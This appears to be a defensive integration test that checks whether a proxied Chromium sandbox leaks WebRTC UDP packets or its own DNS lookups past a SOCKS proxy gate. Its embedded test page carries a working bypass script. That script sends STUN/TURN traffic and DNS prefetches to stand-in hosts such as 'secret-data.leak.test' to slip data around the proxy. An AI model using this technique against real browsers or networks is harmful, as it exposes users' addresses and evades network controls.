// 不經過 SOCKS 轉接的連線：WebRTC 的 UDP，以及 Chromium 自己查的 DNS。由真的接收端確認，不看轉接的紀錄。
// UDP 在哪裡都能測。DNS 要讓系統的 DNS 指向這裡，只能在 Linux 容器裡測；其他環境會顯示「略過」與原因，不算通過；設了 CI 就直接失敗。完整執行：
//   docker build --target test -t tester-test .
//   docker run --rm --shm-size=1g --dns 127.0.0.1 tester-test npx vitest run --project browser tests/integration/browser/leak.test.ts
import { createSocket, type Socket } from "node:dgram";
import { once } from "node:events";
import { readFileSync } from "node:fs";
import { networkInterfaces } from "node:os";
import { chromium } from "playwright";
import { afterAll, beforeAll, describe, expect, test } from "vitest";
import { startGate } from "../../../src/server/browser/gate.ts";
import { serve } from "./support.ts";
import { withTask } from "./task-support.ts";

const ownDns = process.platform === "linux" && /^nameserver\s+127\.0\.0\.1$/m.test(readFileSync("/etc/resolv.conf", "utf8"));
const NO_DNS = "系統的 DNS 沒有指向測試用的伺服器；請在 Linux 容器加 --dns 127.0.0.1 執行（指令見檔案開頭）";
const address = Object.values(networkInterfaces()).flatMap((list) => list ?? []).find((a) => !a.internal && a.family === "IPv4")?.address ?? "127.0.0.1";
let udp: Socket, dns: Socket | null = null, site: Awaited<ReturnType<typeof serve>>, packets = 0, queries: string[] = [], done = () => {};

const page = (port: number) => String.raw`<!doctype html><meta charset="utf-8"><title>繞過轉接</title><p>攻擊中</p>
<link rel="dns-prefetch" href="//prefetch.leak.test"><link rel="preconnect" href="https://preconnect.leak.test">
<script>(async () => {
  const at = "${address}:${port}", login = { username: "u", credential: "p" };
  const make = (iceServers) => new RTCPeerConnection({ iceServers });
  const talk = async (a, b) => {
    a.onicecandidate = (e) => e.candidate && b.addIceCandidate(e.candidate).catch(() => {});
    a.createDataChannel("x");
    await a.setLocalDescription(await a.createOffer());
    await b.setRemoteDescription(a.localDescription);
    await b.setLocalDescription(await b.createAnswer());
    await a.setRemoteDescription(b.localDescription);
    // 直接指定對方位址，不需要任何伺服器
    await a.addIceCandidate({ candidate: "candidate:1 1 udp 2122260223 ${address} ${port} typ host", sdpMid: "0", sdpMLineIndex: 0 }).catch(() => {});
  };
  for (const servers of [[{ urls: "stun:" + at }], [{ urls: "turn:" + at + "?transport=udp", ...login }], [{ urls: "stun:secret-data.leak.test:${port}" }], [{ urls: "turn:secret-tcp.leak.test:443?transport=tcp", ...login }], [{ urls: "turns:secret-tls.leak.test:443?transport=tcp", ...login }], []]) talk(make(servers), make([])).catch(() => {});
  await new Promise((go) => setTimeout(go, 6000));
  await fetch("/done");
})();</script>`;

/** 只回答 A 紀錄，讓瀏覽器接著真的連過去。 */
function answer(query: Buffer): Buffer {
  let at = 12;
  const labels: string[] = [];
  while (query[at]) { labels.push(query.toString("latin1", at + 1, at + 1 + query[at]!)); at += query[at]! + 1; }
  const type = query.readUInt16BE(at + 1), question = query.subarray(12, at + 5), found = type === 1;
  queries.push(labels.join(".").toLowerCase());
  const record = found ? Buffer.from([0xc0, 12, 0, 1, 0, 1, 0, 0, 0, 5, 0, 4, ...address.split(".").map(Number)]) : Buffer.alloc(0);
  return Buffer.concat([query.subarray(0, 2), Buffer.from([0x81, 0x80, 0, 1, 0, found ? 1 : 0, 0, 0, 0, 0]), question, record]);
}

beforeAll(async () => {
  udp = createSocket("udp4").on("message", () => { packets++; });
  udp.bind(0, "0.0.0.0");
  await once(udp, "listening");
  if (ownDns) {
    const server = dns = createSocket("udp4");
    server.on("message", (query, from) => server.send(answer(query), from.port, from.address));
    server.bind(53, "127.0.0.1");
    await once(server, "listening");
  }
  site = await serve((req, res) => {
    if (req.url === "/done") done();
    res.setHeader("content-type", "text/html; charset=utf-8");
    res.end(req.url === "/" ? page(udp.address().port) : "");
  });
});
afterAll(async () => { udp?.close(); dns?.close(); await site?.close(); });
const finished = () => new Promise<void>((go) => { done = go; });

/** 同樣的網頁各開一次；UDP 與 DNS 分開判定，才看得出哪一種沒有檢查。 */
const CASES = {
  "只設定轉接（對照）": async () => {
    const gate = await startGate(), wait = finished();
    gate.allow([site.origin]);
    const browser = await chromium.launch({ channel: "chromium", proxy: { server: gate.server }, args: ["--force-webrtc-ip-handling-policy=disable_non_proxied_udp"] });
    try { await (await browser.newPage()).goto(site.origin); await wait; } finally { await browser.close(); gate.close(); }
  },
  "可讀公開網路的圖片": () => visit(true),
  "完全不連公開網路": () => visit(false),
};
async function visit(publicAssets: boolean): Promise<void> {
  const wait = finished();
  await withTask({ startUrl: site.origin }, async () => { await wait; }, { publicAssets });
}

describe.each(Object.entries(CASES))("%s", (name, open) => {
  const leaks = name.includes("對照");
  let seen: { packets: number; queries: string[] };
  beforeAll(async () => { packets = 0; queries = []; await open(); seen = { packets, queries }; }, 120_000);

  test(leaks ? "UDP 會繞過去" : "送不出任何 UDP 封包", () => { if (leaks) expect(seen.packets).toBeGreaterThan(0); else expect(seen.packets).toBe(0); });
  test(leaks ? "DNS 會繞過去" : "送不出任何 DNS 查詢", ({ skip }) => {
    if (process.env.CI) expect(ownDns, NO_DNS).toBe(true); // 自動測試環境少了設定就要失敗，不能靠略過混過去
    skip(!ownDns, NO_DNS);
    if (leaks) expect(seen.queries).toContain("secret-data.leak.test");
    else expect(seen.queries.filter((x) => x !== "registry.npmjs.org")).toEqual([]); // 用 npx 執行測試時，npm 會自己檢查更新
  });
});
